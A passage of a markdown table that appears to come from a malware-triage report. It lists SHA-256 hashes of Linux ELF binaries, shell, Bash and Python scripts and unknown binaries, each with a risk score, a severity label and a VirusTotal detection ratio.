| `7a9da7d10aa80b0f9e2e3f9e518030c86026a636e0b6de35905e15dd4c8e3e2d` | ELF Binary (Linux executable) (x86-64 64-bit) | `7a9da7d10aa80b0f...` | 46/100 | 🟡 MEDIUM | **40/74** 🔴 |
| `7b1cbba56bb80e185cdf2097f5716c31d7e0f88f28ad7220b3b5a2cf73859ec8` | Bash Script | `7b1cbba56bb80e18...` | 75/100 | 🔴 HIGH | **38/74** 🔴 |
| `7b5c77e490b373b810ff6039dbd34875618267126ddcddfe3b62b08c7120e298` | Unknown binary | `7b5c77e490b373b8...` | 10/100 | 🟢 LOW | Not in VT |
| `7b61a0032297d2b400d3dd5e69556a8ca31adb717464c247aaf997f4b4de26f6` | Unknown binary | `7b61a0032297d2b4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `7c17196772b0ee593ba0ba4ca0745ae229104528393164daa0deb55a1f931182` | Bash Script | `7c17196772b0ee59...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `7c4924e260187ddf3efc26e2b305fb1ebd333cd15fdb773f37ff3313da732d36` | ELF Binary (Linux executable) (AArch64 64-bit) | `7c4924e260187ddf...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `7da6e84d862ac4605e50d4293100aa6bac4d57b104001937a791c03ec76724b0` | ELF Binary (Linux executable) (x86-64 64-bit) | `7da6e84d862ac460...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `7e76874a7c3612f333e1dfb68a9d35c111b5f138df4941f7a6005d6c1ebb83bc` | ELF Binary (Linux executable) (ARM 32-bit) | `7e76874a7c3612f3...` | 70/100 | 🔴 HIGH | Not in VT |
| `7e9b5454e72923f97e7ba34e5b5bba0a7eae2414382e62a17f52e647bf04944c` | Shell Script | `7e9b5454e72923f9...` | 58/100 | 🟡 MEDIUM | **22/75** 🔴 |
| `7eeb49a12710a14273958e8a5c0594987416ce88d46e57f5c28906d9ff892c1d` | ELF Binary (Linux executable) (x86-64 64-bit) | `7eeb49a12710a142...` | 35/100 | 🟢 LOW | **13/74** 🔴 |
| `7fd2bd41e693e49cd09260d85864709cc8066f9681b3c2014d9241f128694915` | Shell Script | `7fd2bd41e693e49c...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `8026e59c5c481b8280404ab39e850bb4f412ae43cdd9cfbc8a1dbaa69302903e` | Unknown binary | `8026e59c5c481b82...` | 42/100 | 🟡 MEDIUM | **32/74** 🔴 |
| `806c1a4193780bbdfdc3db8606747edf12cdc16e8b38e318ed86928c5ce95457` | Python Script | `806c1a4193780bbd...` | 74/100 | 🔴 HIGH | **11/75** 🔴 |
| `80c21e15e56b4a956a48ab5826a9e389a8aeadc8e42fc7713739a4603e14bdf4` | ELF Binary (Linux executable) (x86-64 64-bit) | `80c21e15e56b4a95...` | 45/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `80c3fe2ae1062abf56456f52518bd670f9ec3917b7f85e152b347ac6b6faf880` | Unknown binary | `80c3fe2ae1062abf...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `80e404f6a1b7c29380ce6a82ed5379e81b3bd50f9ddfde1ab6a849d30959a3d4` | ELF Binary (Linux executable) (unknown (e_machine=0x14) 32-bit) | `80e404f6a1b7c293...` | 52/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `80ef3c6e9929ca834a0a4b5ce2f833689a69e32f3748083e215e24dbc72831f1` | ELF Binary (Linux executable) (ARM 32-bit) | `80ef3c6e9929ca83...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `81146865197d28df5f8a7be46f09f980b2eb305edd633b35764b2543f5763e1f` | Bash Script | `81146865197d28df...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `81760addaf68ddd3c15a24e180a2991f6fb4ab330a1650e0a363760cd0c36560` | Shell Script | `81760addaf68ddd3...` | 79/100 | 🔴 HIGH | **24/75** 🔴 |
| `83b1a2347d0feee81edb14b0794589ecb30f527f4de820dd2e2359f47ded2291` | ELF Binary (Linux executable) (ARM 32-bit) | `83b1a2347d0feee8...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `844a4dc0d5a523bb37edb535761b978dde5f04b01faa0abbbf7a7dee86261026` | Unknown binary | `844a4dc0d5a523bb...` | 0/100 | 🟢 LOW | Not in VT |
| `84fac1d9c9d83182fa6428365907f7fbeb4c621eb7eb2b2a0140fdcd245b20e9` | ELF Binary (Linux executable) (x86-64 64-bit) | `84fac1d9c9d83182...` | 46/100 | 🟡 MEDIUM | **41/75** 🔴 |
| `85338e737e8b8c9ff9742ebc5bb0b73d91d441774161ad936f14910259d985ba` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `85338e737e8b8c9f...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `85a17fe8e290a224a717445d0f5e819283567101a92945ea10069946dc7e19d8` | Shell Script | `85a17fe8e290a224...` | 62/100 | 🟡 MEDIUM | **31/75** 🔴 |
| `8600929ff019567828202164c6cd62b08223badc1f6dc7216e3e5dcc5501b3c1` | ELF Binary (Linux executable) (ARM 32-bit) | `8600929ff0195678...` | 41/100 | 🟡 MEDIUM | **29/75** 🔴 |
| `863225e8f04a5c54ce5e0581241c8c748a838b7962a811b5ffa5d4eea4370d13` | ELF Binary (Linux executable) (MIPS 32-bit) | `863225e8f04a5c54...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `86d8009adfe4e9af331a946e5a750999fd1a5c73be2ac4f5453b731a3ec75932` | Bash Script | `86d8009adfe4e9af...` | 63/100 | 🟡 MEDIUM | **33/74** 🔴 |
| `86ff9f8a929bf4a61c46da2e2cde2de2cb71f1d6429134c52fad7b82b46e847e` | ELF Binary (Linux executable) (AArch64 64-bit) | `86ff9f8a929bf4a6...` | 30/100 | 🟢 LOW | Not in VT |
| `87a4e8e1c1056ee839eeb03f5108c87ea9bc4b9bce220ab5002f2853b26044b6` | ELF Binary (Linux executable) (ARM 32-bit) | `87a4e8e1c1056ee8...` | 59/100 | 🟡 MEDIUM | **24/75** 🔴 |
| `880d44bc4310c80017e14e1ffed543132168d7ec4bd2c8d9a76c82a9ac5368aa` | ELF Binary (Linux executable) (x86-64 64-bit) | `880d44bc4310c800...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `883fcd561a036e47df05454c20c81160ed36df70478af2dc6f0789e98b4a7b54` | ELF Binary (Linux executable) (x86 32-bit) | `883fcd561a036e47...` | 40/100 | 🟡 MEDIUM | **26/74** 🔴 |
| `885eedb41d5008249366afbedb69879cb793555ed0594b9bfa7f61f0cecfb0c6` | ELF Binary (Linux executable) (ARM 32-bit) | `885eedb41d500824...` | 75/100 | 🔴 HIGH | **37/74** 🔴 |
| `889f8101436dbf4c3d7bf4a8ed9c399bbacedaaf0c64c731eeebcd2cee6f435b` | Bash Script | `889f8101436dbf4c...` | 66/100 | 🟡 MEDIUM | **16/75** 🔴 |
| `88d028a54a136782982817d1d93c89b075b7f04897b0c0681311add7c8712eb6` | ELF Binary (Linux executable) (x86-64 64-bit) | `88d028a54a136782...` | 87/100 | 🔴 HIGH | **44/74** 🔴 |
| `8972c09e4cdb63326e05b97d1275591d1eda33ebe9ab4af9717492c751912bf5` | Bash Script | `8972c09e4cdb6332...` | 60/100 | 🟡 MEDIUM | **25/75** 🔴 |
| `8bb7c5f5bbdf9d1738a2304d6741ea3613737c563dd5b876e6a89942fa469e10` | ELF Binary (Linux executable) (x86-64 64-bit) | `8bb7c5f5bbdf9d17...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `8c0da2c903eaf8aeeaef90db5ff708313ff807673da59e70edf2a2569d77b332` | ELF Binary (Linux executable) (MIPS 32-bit) | `8c0da2c903eaf8ae...` | 44/100 | 🟡 MEDIUM | **36/74** 🔴 |
| `8df2346597e0e753d3256cdf100f846664706ce81942531aab44e39a80dd2077` | ELF Binary (Linux executable) (ARM 32-bit) | `8df2346597e0e753...` | 58/100 | 🟡 MEDIUM | **21/75** 🔴 |
| `8e1a67a5c03b3cd818f046c7a1605afccc0ee5ce437a0d099881f1872b54bc70` | ELF Binary (Linux executable) (x86 32-bit) | `8e1a67a5c03b3cd8...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `8e5214c220d8b78bb694ec350dbcabaeba5b1597df13805570ff1b6ba17610c1` | ELF Binary (Linux executable) (x86-64 64-bit) | `8e5214c220d8b78b...` | 45/100 | 🟡 MEDIUM | **38/73** 🔴 |
| `8e7395ed4110a27c717f63cd7e039b19939c87c9283710108ebc38946f4fbf98` | Shell Script | `8e7395ed4110a27c...` | 62/100 | 🟡 MEDIUM | **6/75** 🔴 |
| `8ebb41b0bfd24c9f2525723c51b6612aade42f84591e2323417636886774d49a` | ELF Binary (Linux executable) (MIPS 32-bit) | `8ebb41b0bfd24c9f...` | 45/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `8ec920a35a7c6dd60e4aeb3b1ed09cd344f4c5191d4314a05ce72bf757377c86` | ELF Binary (Linux executable) (AArch64 64-bit) | `8ec920a35a7c6dd6...` | 42/100 | 🟡 MEDIUM | **32/74** 🔴 |
| `8ee57538c54d91114aaf824330878c6bca5e905f32a7d4ee7517e1efd364e19c` | Unknown binary | `8ee57538c54d9111...` | 56/100 | 🟡 MEDIUM | **40/74** 🔴 |
| `8f96d5a5cd41a687f19e53ba7d9f2dc649227b9d27af957e55c480ea22cb30a3` | Shell Script | `8f96d5a5cd41a687...` | 74/100 | 🔴 HIGH | **10/74** 🔴 |
| `8ff4ec9fecd2414e0e82ca2807ee983d11ba67a85b4ffe2fa0ac1cbe0679d5fb` | Unknown binary | `8ff4ec9fecd2414e...` | 0/100 | 🟢 LOW | Not in VT |
| `9066ac0e2cc708b8cf5ced8e5b7d9d754f848c5769521a2db252bf518616ef33` | ELF Binary (Linux executable) (x86-64 64-bit) | `9066ac0e2cc708b8...` | 40/100 | 🟡 MEDIUM | **26/74** 🔴 |
| `929701008125359f5a4560283c720355cf987868005f48fa8a3df85de1e905f8` | ELF Binary (Linux executable) (x86-64 64-bit) | `929701008125359f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `938d5d3054da170715410084aef8fc7d029a4adf6e622b4245619ec0cc3bddf2` | ELF Binary (Linux executable) (MIPS 32-bit) | `938d5d3054da1707...` | 52/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `93e71b122a432c2b7acf6a5db6ee3e42e792ef240acee466c4310b052e2416db` | Shell Script | `93e71b122a432c2b...` | 62/100 | 🟡 MEDIUM | **31/73** 🔴 |
| `941efe52eb858311653bf2c1e855555cf735896d500f11ea90aaf7e93d1faa3f` | ELF Binary (Linux executable) (ARM 32-bit) | `941efe52eb858311...` | 87/100 | 🔴 HIGH | **44/75** 🔴 |
| `945afece38f108d7c1c5c71e785fbf452f7de803ca1f207e6eae1f9dd3d5ae80` | ELF Binary (Linux executable) (ARM 32-bit) | `945afece38f108d7...` | 86/100 | 🔴 HIGH | **39/73** 🔴 |
| `948252b47f283f37068e4df704dc3b426a6f4ca2f9d489785a5b4c219e89bfc3` | ELF Binary (Linux executable) (ARM 32-bit) | `948252b47f283f37...` | 38/100 | 🟢 LOW | **22/75** 🔴 |
| `9646ec7df450cf35e898623f8eb1dd3fe66569730156d0bb055d04ebb5272afc` | Unknown binary | `9646ec7df450cf35...` | 55/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `97268f6b6a4daa31ec849f6535545badda10045bd584c3c14c885ec1e504af17` | Bash Script | `97268f6b6a4daa31...` | 55/100 | 🟡 MEDIUM | **13/75** 🔴 |
| `97a1e6f817d44a4f8b07fdebaf9357786742096c470eb5d78e789b6bb53979bb` | ELF Binary (Linux executable) (x86-64 64-bit) | `97a1e6f817d44a4f...` | 43/100 | 🟡 MEDIUM | **34/74** 🔴 |
| `97bd637e85a43b1dcf4a98b4a5d7fe041050ef56521f3a1944432092832a7e1d` | Bash Script | `97bd637e85a43b1d...` | 60/100 | 🟡 MEDIUM | Not in VT |
| `97e5f3961aa9b4b9915df76d888f6ffee14b520871f1cc9ee1be21aed99b8d29` | ELF Binary (Linux executable) (ARM 32-bit) | `97e5f3961aa9b4b9...` | 64/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `980b0ae99d84941d6765e14ad1c353069d13e3b0c26aba82ee3db08c6885cb43` | Unknown binary | `980b0ae99d84941d...` | 32/100 | 🟢 LOW | **7/75** 🔴 |
| `98792483aed3a9e0105cdaca1d5208916c07c45e0c46229e221a753fe3db0d30` | ELF Binary (Linux executable) (ARM 32-bit) | `98792483aed3a9e0...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `99eb3db242fe9195e0d63f93ea0d498454841620b556a5f4d7a3aaa336842520` | ELF Binary (Linux executable) (x86-64 64-bit) | `99eb3db242fe9195...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `9a64950f2bb05730b62ce2be6324e9be31efee78b581bdcb609249a9077b75cd` | ELF Binary (Linux executable) (MIPS 32-bit) | `9a64950f2bb05730...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `9b3fde5cad3037c0ed14a74c1d9b339081b7eb53dbcb2057573834a9d37a4db3` | ELF Binary (Linux executable) (x86-64 64-bit) | `9b3fde5cad3037c0...` | 47/100 | 🟡 MEDIUM | **43/75** 🔴 |
| `9c1706f25c502852bbc7b7bb9477392e17d9e7f6e33c9aec3a8a7ffa04a74a6c` | ELF Binary (Linux executable) (x86-64 64-bit) | `9c1706f25c502852...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `9c67e4693e9c4cbcc2daadb3a09722977c4b5f90c31c7a5815d8be4ba371dc3f` | ELF Binary (Linux executable) (ARM 32-bit) | `9c67e4693e9c4cbc...` | 84/100 | 🔴 HIGH | **36/75** 🔴 |
| `9cbbeb3f16791eb75f9dd1311268e2d6f584d442320b1ff453c5e12903b30f7b` | Unknown binary | `9cbbeb3f16791eb7...` | 55/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `9e2e7f57fa1f117b911b741e29fde7a53c047ed34ceb3ccef354db2bb4c38017` | ELF Binary (Linux executable) (MIPS 32-bit) | `9e2e7f57fa1f117b...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `9e5b93d3095f577136717e6aae8b51fea50d66ef9123eedccfc23b8faebf6d6c` | ELF Binary (Linux executable) (x86-64 64-bit) | `9e5b93d3095f5771...` | 44/100 | 🟡 MEDIUM | **35/74** 🔴 |
| `9f50ff1eb3f4d67a685791f56e38a9ec1d7368b1f16e42b603857672a3f448cf` | ELF Binary (Linux executable) (x86-64 64-bit) | `9f50ff1eb3f4d67a...` | 47/100 | 🟡 MEDIUM | **43/74** 🔴 |
| `9f8d432eeedead73a1cd05de35b67816391585df5db0a1494d1806b56552edca` | Unknown binary | `9f8d432eeedead73...` | 0/100 | 🟢 LOW | Not in VT |
| `a0deb39daf7dc464683eff03f1229aeefb952538ddfeb8101052d27caa6b27a8` | Unknown binary | `a0deb39daf7dc464...` | 0/100 | 🟢 LOW | Not in VT |
| `a151d3f4f2422531f30a843ffb35479596c86722bb103bdf8591105687f9b125` | ELF Binary (Linux executable) (x86-64 64-bit) | `a151d3f4f2422531...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `a19db3d3c0a66608e9ab3652aaf2cfde36328111f9b3423d999e2ecdbc9e0ffe` | Unknown binary | `a19db3d3c0a66608...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `a270f2f820b4174364705ae20819cc94e6d6537562eb0e6c0e5b81bbd9a3e456` | Unknown binary | `a270f2f820b41743...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `a2e4bffad60c28b5b7014035c42a4af7d3186fc0ce19fba0695d506ee2787796` | Bash Script | `a2e4bffad60c28b5...` | 70/100 | 🔴 HIGH | Not in VT |
| `a2f3d6d2bd82a65939f4e939bce242e8e246014fb3a9a9d5c3769ed7dcfffe24` | Unknown binary | `a2f3d6d2bd82a659...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `a485511f190cca50a45098bddd4f45f7bdeb8467f12cf726d1659fa3326aa5be` | ELF Binary (Linux executable) (x86 32-bit) | `a485511f190cca50...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `a48c84f1ce12eecb900ffee1e4c62338986eb771c873e58799fb4b3c3be7e26c` | ELF Binary (Linux executable) (x86 32-bit) | `a48c84f1ce12eecb...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `a509a971533ed05fff3536583fb6e39d24e98472aafa2c06da0eea6df6617e07` | Shell Script | `a509a971533ed05f...` | 60/100 | 🟡 MEDIUM | **25/73** 🔴 |
| `a531f3e6224862abd00091c4955d535ace2bb886df53bdcd59c3a32b44c93629` | ELF Binary (Linux executable) (x86-64 64-bit) | `a531f3e6224862ab...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `a62694b9dd36c5e9ebf016125df88a879c248383775584d67471dc3bd93fa68f` | ELF Binary (Linux executable) (ARM 32-bit) | `a62694b9dd36c5e9...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `a68a4a508a26b77c50c15243812abfc34188cb2c2459fd97d8f0ff80277dbd02` | ELF Binary (Linux executable) (ARM 32-bit) | `a68a4a508a26b77c...` | 70/100 | 🔴 HIGH | Not in VT |
| `a6ea67372e5b31bfd633d9745541577e9f3edb39f0eea75cf9679b632ca04908` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `a6ea67372e5b31bf...` | 53/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `a6fbbdec757b0fe91ea18dc3d9f7b379c18ca49eeef63afaea8da3c9385b1049` | ELF Binary (Linux executable) (x86-64 64-bit) | `a6fbbdec757b0fe9...` | 46/100 | 🟡 MEDIUM | **40/74** 🔴 |
| `a7736dcdbdcfb5fe804d00c2d11dcb7b1ecf31b9d8da65941e1a8c0c7bd64f4e` | ELF Binary (Linux executable) (MIPS 32-bit) | `a7736dcdbdcfb5fe...` | 43/100 | 🟡 MEDIUM | **32/72** 🔴 |
| `a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2` | Unknown binary | `a8460f446be54041...` | 12/100 | 🟢 LOW | **32/75** 🔴 |
| `a852f8958a507f7823fed1a0610df893b90758affeee2196fb9bddadbac06344` | ELF Binary (Linux executable) (x86-64 64-bit) | `a852f8958a507f78...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `a85f91fefbe5bd7554306390160a8e55c02f502ab4ce88bb347fe17992d16f65` | Bash Script | `a85f91fefbe5bd75...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |
| `a8fbb5195a6e792c94f0945e11e3b4e07485f1f80cf3a87fad81dd6718ce609b` | ELF Binary (Linux executable) (x86-64 64-bit) | `a8fbb5195a6e792c...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `a9a88341ffe047b961e0ee3f2a50b4b1322dcae176aa690fadfcd24c7c67cb52` | Bash Script | `a9a88341ffe047b9...` | 70/100 | 🔴 HIGH | Not in VT |
| `a9b88512ba552d7c5f283e2e1e070428b0f99db8c4c3b761a51aa2cb0af81015` | ELF Binary (Linux executable) (ARM 32-bit) | `a9b88512ba552d7c...` | 85/100 | 🔴 HIGH | **38/75** 🔴 |
| `aa23c2caeb41f7612e871b0179b9191caa2e5fde2c963216dc6abdd02d826d42` | Shell Script | `aa23c2caeb41f761...` | 53/100 | 🟡 MEDIUM | **9/72** 🔴 |
| `aa62e819aa0dac63aea2317a4c038cd88eefe2bc8502de24f56ab22262b29fe9` | Unknown binary | `aa62e819aa0dac63...` | 0/100 | 🟢 LOW | Not in VT |
| `aa92fb3015e189bd59372a0fb43708d6127f936e7a4ede2c424d906023e0cfbe` | ELF Binary (Linux executable) (ARM 32-bit) | `aa92fb3015e189bd...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `ab1aa8beaecaf9d5f4f03122bd0f63801f02c8f4d3d2b69d5996bcc9268a0bbf` | Unknown binary | `ab1aa8beaecaf9d5...` | 20/100 | 🟢 LOW | Not in VT |
| `ad19b70c4e523ef24baf5e062d2200e139b619b56049219d41cd0397faff2c40` | Shell Script | `ad19b70c4e523ef2...` | 61/100 | 🟡 MEDIUM | **28/75** 🔴 |
| `ad2c2ec738ac3b8e517ccc21b33167316434fb0cb27af247d4087a30820aa66a` | ELF Binary (Linux executable) (x86-64 64-bit) | `ad2c2ec738ac3b8e...` | 40/100 | 🟡 MEDIUM | **26/74** 🔴 |
| `ad46b84535afa896a979ddb95ed5437186525e385abb739c4a259260e502221e` | Shell Script | `ad46b84535afa896...` | 67/100 | 🟡 MEDIUM | **19/73** 🔴 |
| `ae8d459595257f2f22c9d1ff74c4fb8a91643fad7899b57556496716692b904e` | Unknown binary | `ae8d459595257f2f...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `af062bc5584636c98907b1c0b8e8e8632b860b9af789c023284f797303dc7e0c` | ELF Binary (Linux executable) (MIPS 32-bit) | `af062bc5584636c9...` | 45/100 | 🟡 MEDIUM | **37/74** 🔴 |
| `b0215599b23e675722bc4fa164ddd1ae79d25fe38d3af14852798183425e8d30` | ELF Binary (Linux executable) (ARM 32-bit) | `b0215599b23e6757...` | 70/100 | 🔴 HIGH | Not in VT |
| `b0a92514df516b4d386bf55b419c620225d4c5e020ea93fc48183fa72b226ba8` | ELF Binary (Linux executable) (MIPS 32-bit) | `b0a92514df516b4d...` | 42/100 | 🟡 MEDIUM | **31/72** 🔴 |
| `b0cb295ee53ada54d9c76ceb66b2359dda58fd484f0155fab87f0e8813fffc1c` | Bash Script | `b0cb295ee53ada54...` | 61/100 | 🟡 MEDIUM | **29/75** 🔴 |
| `b1382d28cde143d28367944962e5b5fc01161663e6c34913ffb1d48e9242f1f1` | ELF Binary (Linux executable) (AArch64 64-bit) | `b1382d28cde143d2...` | 30/100 | 🟢 LOW | Not in VT |
| `b1633346a694467b99d9596fe36d0cc88ff1f82f8e86f1c53d3218de1839a43e` | Python Script | `b1633346a694467b...` | 70/100 | 🔴 HIGH | **26/75** 🔴 |
| `b16e15764b8bc06c5c3f9f19bc8b99fa48e7894aa5a6ccdad65da49bbf564793` | Unknown binary | `b16e15764b8bc06c...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `b18ef28c6c0ab3b74f2eb936fe611ecab8ac0527d0ce9da11eb029c69eb4b32a` | ELF Binary (Linux executable) (x86-64 64-bit) | `b18ef28c6c0ab3b7...` | 86/100 | 🔴 HIGH | **40/74** 🔴 |
| `b1b8308d882329d9d10fed76e51cbdcba10a899abeeda81cda4764f61a4804d1` | Unknown binary | `b1b8308d882329d9...` | 56/100 | 🟡 MEDIUM | **39/73** 🔴 |
| `b1e4374da060cb4bf9ff872f3e060486d9cd400519e0b2823f61670d64148ab4` | ELF Binary (Linux executable) (x86-64 64-bit) | `b1e4374da060cb4b...` | 45/100 | 🟡 MEDIUM | **38/74** 🔴 |
| `b20f39fc00d242e706b6c30367ad811c676e0575050a4ec2f30104b696944b49` | ELF Binary (Linux executable) (x86-64 64-bit) | `b20f39fc00d242e7...` | 40/100 | 🟡 MEDIUM | **26/74** 🔴 |
| `b25c3c740aead577c7c89894e80ee57c63d5acd78e62d789213fda023bfbaf3c` | Bash Script | `b25c3c740aead577...` | 74/100 | 🔴 HIGH | **36/75** 🔴 |
| `b27ef08567ef869766b94747011a57bd187040fc114927b4b22d29a894bd03a1` | Bash Script | `b27ef08567ef8697...` | 57/100 | 🟡 MEDIUM | **19/73** 🔴 |
| `b2e7ae5008d7e9f244ee9ac5fa9f276a8920fac0d968c40129a552e576ec8855` | Unknown binary | `b2e7ae5008d7e9f2...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `b5147693ed4a8744cd3c32e2a2b8c6ec77acc6c8f0494b994398161a0ba009c5` | Shell Script | `b5147693ed4a8744...` | 42/100 | 🟡 MEDIUM | **5/75** 🔴 |
| `b554626d55b7f6104c10217c4f3d61dec4228e803cf9ac4aa4051d6df681ce37` | Unknown binary | `b554626d55b7f610...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `b593c1e45032da3554fa90659ee6ff0d816ce9cb2e5c59b83f3394bad845e31d` | ELF Binary (Linux executable) (AArch64 64-bit) | `b593c1e45032da35...` | 30/100 | 🟢 LOW | Not in VT |
| `b5eec555aa0e07b1af33a0ec195a3fb195e1543339d22305fffbfa7e6a7b4381` | Bash Script | `b5eec555aa0e07b1...` | 65/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `b65b8dd173d10c56ee2193b6cda16d4ad0912de28ed98cf36d46023fcc78a793` | ELF Binary (Linux executable) (x86-64 64-bit) | `b65b8dd173d10c56...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `b694d9c69417fe8514f2ab80e7f73af18e0653ca774e4eb14c74a3775d69cc4a` | Bash Script | `b694d9c69417fe85...` | 75/100 | 🔴 HIGH | **38/75** 🔴 |
| `b6aa0f132c4e9f1456464d8a3fd55a309ed984077e020de89f4d9a8ffca84613` | Bash Script | `b6aa0f132c4e9f14...` | 63/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `b6be464cfa1aa3da36b87ef66352befa6a393c097d70deb68a19fe65fdb7955b` | Unknown binary | `b6be464cfa1aa3da...` | 0/100 | 🟢 LOW | Not in VT |
| `b7a91c8f10e64ce50ed08bacb03930d1e21af876463f005ec4b11f3ed5f59adf` | ELF Binary (Linux executable) (MIPS 32-bit) | `b7a91c8f10e64ce5...` | 59/100 | 🟡 MEDIUM | **48/75** 🔴 |
| `b92cccfed2e943993a36c44049ede7070d7bf0431b1907a48e8b2339422ea45c` | ELF Binary (Linux executable) (x86 32-bit) | `b92cccfed2e94399...` | 30/100 | 🟢 LOW | Not in VT |
| `b992e0488abed5c19f215626dee38cc4b7b92b918ab194e276924a462aa97c3f` | ELF Binary (Linux executable) (ARM 32-bit) | `b992e0488abed5c1...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `b9e7aa99fbaecf230300030d7fb27cd36114cc20b8d1b3a86306b89961314828` | Unknown binary | `b9e7aa99fbaecf23...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `ba94350c0df51ffebfc75e2a721c46b6cbe63ae94450ba8e3cc58a319ed3f17b` | ELF Binary (Linux executable) (MIPS 32-bit) | `ba94350c0df51ffe...` | 41/100 | 🟡 MEDIUM | **28/75** 🔴 |
| `ba9ca1f7995ad2647cab12e384331ceef0047331623371a974b88c4d51cda627` | Bash Script | `ba9ca1f7995ad264...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `baf25a0c5669269aaa9ce31a1e827e7ef3870691538542a4ed21ff5f746aea11` | ELF Binary (Linux executable) (x86-64 64-bit) | `baf25a0c5669269a...` | 47/100 | 🟡 MEDIUM | **42/74** 🔴 |
| `bc917f6bbce0845d39c27ee8147a140bf5ab594f50558024f0ec925864ec69c7` | ELF Binary (Linux executable) (MIPS 32-bit) | `bc917f6bbce0845d...` | 30/100 | 🟢 LOW | Not in VT |
| `bcc130d7635ef1ef7350d3135bf3e4abb606dce75f1972636144f96b12839425` | Bash Script | `bcc130d7635ef1ef...` | 73/100 | 🔴 HIGH | **33/74** 🔴 |
| `bcfbd1d0c98844ddd4795a6df4e6431a494a0320c72413f188b50140cd30f506` | ELF Binary (Linux executable) (ARM 32-bit) | `bcfbd1d0c98844dd...` | 87/100 | 🔴 HIGH | **43/75** 🔴 |
| `bd065fb5504cd702dba8d6216d836617021e25be3002dc0bc8db43402ba7af55` | ELF Binary (Linux executable) (MIPS 32-bit) | `bd065fb5504cd702...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `be22794d92d557c69a9b8cb7436b8faf028d662d3f096e7f64ad3534059af6dc` | Bash Script | `be22794d92d557c6...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `be24e3ff143568fc82e42ed4aeee92e3f6f58c5fe3c5bb442cf4b998c90463d2` | ELF Binary (Linux executable) (AArch64 64-bit) | `be24e3ff143568fc...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `be6ff334e001d7ddd14ef3b3d4c86bbafe8f06177a68f3db96488e46f83ee89a` | Unknown binary | `be6ff334e001d7dd...` | 0/100 | 🟢 LOW | Not in VT |
| `bf8b6b4846ad542696304b6d7e339d2c1425cd27aa61ac48df08c1de2dc4fabb` | ELF Binary (Linux executable) (x86-64 64-bit) | `bf8b6b4846ad5426...` | 45/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `bfb4fc546e7c80572a85cea5828f27621dcefb05a35c06685e43cc67f8d3a48b` | ELF Binary (Linux executable) (ARM 32-bit) | `bfb4fc546e7c8057...` | 45/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `c0523063abe84c4064e3fad4f5503f9a7ea500420ddf909ef4ae1979da45cc15` | Shell Script | `c0523063abe84c40...` | 81/100 | 🔴 HIGH | **28/75** 🔴 |
| `c14491979811b95f025be5274feb90ff296bcd4438c99f9121c8a5a7de8c4274` | ELF Binary (Linux executable) (ARM 32-bit) | `c14491979811b95f...` | 56/100 | 🟡 MEDIUM | **41/75** 🔴 |
| `c2069884a795c4bea4565f69acde008d23473d9b9b80fd76ca125a042d4cbe73` | ELF Binary (Linux executable) (AArch64 64-bit) | `c2069884a795c4be...` | 62/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `c2d46e3684e14b18accac3fe1f55f5532b31474e428de4ee5089c87a11e7b1d1` | Unknown binary | `c2d46e3684e14b18...` | 0/100 | 🟢 LOW | Not in VT |
